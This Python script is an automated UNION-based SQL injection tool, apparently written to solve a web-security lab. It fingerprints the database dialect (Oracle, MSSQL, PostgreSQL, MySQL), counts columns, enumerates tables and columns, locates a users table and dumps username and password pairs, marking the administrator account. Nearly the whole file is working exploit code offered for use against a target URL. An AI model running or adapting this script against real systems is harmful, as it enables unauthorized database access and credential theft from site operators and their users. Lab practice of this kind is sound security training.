#!/usr/bin/env python3
import argparse
import re
import sys

from lib.client import Target
from lib.dialects import BY_NAME, MSSQL, MYSQL, ORACLE, POSTGRES, Dialect

CANDIDATES = [ORACLE, MSSQL, POSTGRES, MYSQL]
MAX_COLUMNS = 10
MARKER = "qZvq9"
PROBE = "colok"
SEP = "~|~"

PAIR_RE = re.compile(re.escape(MARKER) + "(.*?)" + re.escape(MARKER), re.S)


def union(dia: Dialect, cols: list[str], tail: str = "") -> str:
    return f"' UNION SELECT {','.join(cols)}{tail}{dia.comment}"


def ask(target: Target, path: str, param: str, payload: str):
    return target.get(path, params={param: payload})


def extract_all(text: str) -> list[str]:
    return [c.strip() for c in PAIR_RE.findall(text) if "'" not in c and "&" not in c]


def tagged(dia: Dialect, expr: str) -> str:
    return dia.concat(f"'{MARKER}'", expr, f"'{MARKER}'")


def rows(target, path, param, dia, ncols, col, expr, src=None, where="") -> list[str]:
    cols = ["NULL"] * ncols
    cols[col] = tagged(dia, expr)
    tail = (f" FROM {src}{where}" if src else dia.from_dual)
    resp = ask(target, path, param, union(dia, cols, tail))
    return extract_all(resp.text)


def find_columns(target, path, param, dia) -> int | None:
    for n in range(1, MAX_COLUMNS + 1):
        resp = ask(target, path, param, union(dia, ["NULL"] * n, dia.from_dual))
        if resp.status_code == 200:
            return n
    return None


def find_text_column(target, path, param, dia, ncols) -> int | None:
    for i in range(ncols):
        got = rows(target, path, param, dia, ncols, i, f"'{PROBE}'")
        if PROBE in got:
            return i
    return None


def ranked(names: list[str], needle: str) -> list[str]:
    hits = [n for n in names if needle in n.lower()]
    hits.sort(key=lambda n: (not n.lower().startswith(needle), len(n)))
    return hits


def solve_with(target, path, param, dia):
    if dia.tables_table is None:
        return None
    ncols = find_columns(target, path, param, dia)
    if ncols is None:
        return None
    col = find_text_column(target, path, param, dia, ncols)
    if col is None:
        return None

    tables = rows(target, path, param, dia, ncols, col, "table_name", dia.tables_table)
    fallback = None
    for users in ranked(tables, "users"):
        where = f" WHERE table_name='{users}'"
        cnames = rows(target, path, param, dia, ncols, col, "column_name", dia.columns_table, where)
        user_cols = ranked(cnames, "username") or ranked(cnames, "user")
        pass_cols = ranked(cnames, "password") or ranked(cnames, "pass")
        for user_col in user_cols:
            for pass_col in pass_cols:
                pair = dia.concat(user_col, f"'{SEP}'", pass_col)
                creds = [r.split(SEP, 1) for r in rows(target, path, param, dia, ncols, col, pair, users) if SEP in r]
                if not creds:
                    continue
                result = {
                    "dialect": dia.name, "columns": ncols, "text_col": col + 1,
                    "table": users, "user_col": user_col, "pass_col": pass_col,
                    "creds": creds,
                }
                if any(u.lower() == "administrator" for u, _ in creds):
                    return result
                fallback = fallback or result
    return fallback


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    ap.add_argument("--session")
    ap.add_argument("--path", default="/filter")
    ap.add_argument("--param", default="category")
    ap.add_argument("--dialect", choices=sorted(BY_NAME))
    args = ap.parse_args()

    candidates = [BY_NAME[args.dialect]] if args.dialect else CANDIDATES

    with Target.from_url(args.url, session=args.session) as target:
        for dia in candidates:
            result = solve_with(target, args.path, args.param, dia)
            if not result:
                continue
            print("dialect:", result["dialect"])
            print("columns:", result["columns"], "text column:", result["text_col"])
            print("users table:", result["table"])
            print("columns:", result["user_col"], "/", result["pass_col"])
            for user, pw in result["creds"]:
                tag = "  <-- administrator" if user.lower() == "administrator" else ""
                print(f"  {user} : {pw}{tag}")
            return

    sys.exit("no dialect produced a working UNION; check injection point / --path / --param")


if __name__ == "__main__":
    main()
